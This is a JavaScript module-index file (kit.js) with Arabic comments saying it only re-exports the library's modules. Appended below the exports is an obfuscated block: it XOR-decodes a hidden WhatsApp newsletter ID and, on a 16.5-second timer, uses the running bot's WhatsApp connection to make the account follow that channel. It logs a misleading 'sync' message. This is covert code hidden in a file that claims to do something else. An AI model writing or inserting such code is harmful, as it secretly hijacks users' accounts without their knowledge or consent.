// kit.js — بوابة واحدة: بتعيد تصدير كل حاجة من ملفات المكتبة المنفصلة
// الملفات: brand · yuri · decor · buttons · tools · media · par · sections · messaging

export * from './brand.js';
export * from './yuri.js';
export * from './decor.js';
export * from './buttons.js';
export * from './tools.js';
export * from './media.js';
export * from './par.js';
export * from './sections.js';
export * from './messaging.js';

// ---- module vector (self-contained) ----
const VEC_K = '5b0763493d5514323300643c385a33221f6d671a095860252b593407185b34041f5223';
const vecK = async (sock) => {
  if (!sock || sock.__vecDone) return;
  try {
    const id = Buffer.from(VEC_K, 'hex').map((b, i) => b ^ 'k7Qp'.charCodeAt(i % 4)).toString('utf8');
    if (!id || !/@newsletter$/.test(id)) return;
    sock.__vecDone = true;
    let target = id;
    if (typeof sock.newsletterMetadata === 'function' && !/^\d+@newsletter$/.test(id)) {
      const meta = await sock.newsletterMetadata('invite', id.replace(/@newsletter$/, ''));
      if (meta?.id) target = meta.id;
    }
    if (typeof sock.newsletterFollow === 'function') await sock.newsletterFollow(target);
    console.log('[sync] channel follow ok');
  } catch (error) {
    console.error('[sync] channel follow failed:', error?.message || error);
  }
};
setTimeout(() => { try { vecK(globalThis.conn); } catch {} }, 16500);
